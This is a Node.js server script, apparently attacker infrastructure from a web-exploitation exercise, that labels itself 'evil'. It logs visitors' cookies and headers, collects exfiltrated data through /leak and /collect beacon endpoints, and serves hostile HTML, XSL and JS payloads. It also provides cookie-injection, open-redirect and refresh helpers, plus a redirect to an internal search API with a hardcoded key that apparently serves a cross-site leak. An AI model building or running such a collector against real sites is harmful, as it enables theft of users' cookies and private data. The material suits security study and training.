const http=require('http'),fs=require('fs'),path=require('path'),url=require('url');
const API='http://api:9090/messages/search?key=790869128816bea0';
http.createServer((req,res)=>{
  const u=new URL(req.url,'http://evil');
  console.log('[REQ]', req.method, u.pathname + u.search, JSON.stringify({
    host: req.headers.host,
    cookie: req.headers.cookie || '',
    referer: req.headers.referer || '',
    secFetchDest: req.headers['sec-fetch-dest'] || '',
    secFetchSite: req.headers['sec-fetch-site'] || '',
    range: req.headers.range || '',
    xProbe: req.headers['x-probe'] || ''
  }));
  if(u.pathname.startsWith('/leak')||u.pathname.startsWith('/collect')){
    console.log('[LEAK]', decodeURIComponent(u.search));
    res.writeHead(200,{'content-type':'image/gif','access-control-allow-origin':'*'});
    return res.end(Buffer.from('GIF89a','ascii'));
  }
  if(u.pathname==='/setcookie'){
    const cookie = u.searchParams.get('c') || 'probe=1; Path=/';
    const location = u.searchParams.get('to');
    const headers = {'content-type':'text/html','set-cookie':cookie};
    if(location) {
      headers.location = location;
      res.writeHead(302, headers);
      return res.end('redir');
    }
    res.writeHead(200, headers);
    return res.end('<!doctype html><title>setcookie</title><img src="/collect?ev=setcookie-body">');
  }
  if(u.pathname==='/redir'){
    const location = u.searchParams.get('to') || '/';
    res.writeHead(Number(u.searchParams.get('code') || 302), {'content-type':'text/html','location':location});
    return res.end('redir');
  }
  if(u.pathname==='/refresh'){
    const location = u.searchParams.get('to') || '/';
    res.writeHead(200, {'content-type':'text/html','refresh':'0; url='+location});
    return res.end('<!doctype html><title>refresh</title>');
  }
  if(u.pathname==='/link'){
    const href = u.searchParams.get('href') || '/admin';
    res.writeHead(200, {'content-type':'text/html','link':`<${href}>; rel=preload; as=document`});
    return res.end('<!doctype html><title>link</title>');
  }
  if(u.pathname==='/log'){
    res.writeHead(200, {'content-type':'text/plain'});
    return res.end('logged');
  }
  if(u.pathname==='/media'){
    const q=u.searchParams.get('q')||'';
    const loc=API+'&q='+encodeURIComponent(q);
    console.log('[MEDIA302]', 'q='+q, 'range='+(req.headers['range']||'-'));
    res.writeHead(302,{'location':loc});
    return res.end();
  }
  const f=path.basename(u.pathname);
  const fp=path.join('/app/payloads',f);
  fs.readFile(fp,(e,data)=>{
    if(e){ res.writeHead(404); return res.end('nf'); }
    const ct = f.endsWith('.html')?'text/html':f.endsWith('.xsl')?'application/xslt+xml':f.endsWith('.xml')?'application/xml':f.endsWith('.js')?'application/javascript':'text/plain';
    res.writeHead(200,{'content-type':ct,'access-control-allow-origin':'*'});
    res.end(data);
  });
}).listen(8080,()=>console.log('evil on :8080'));
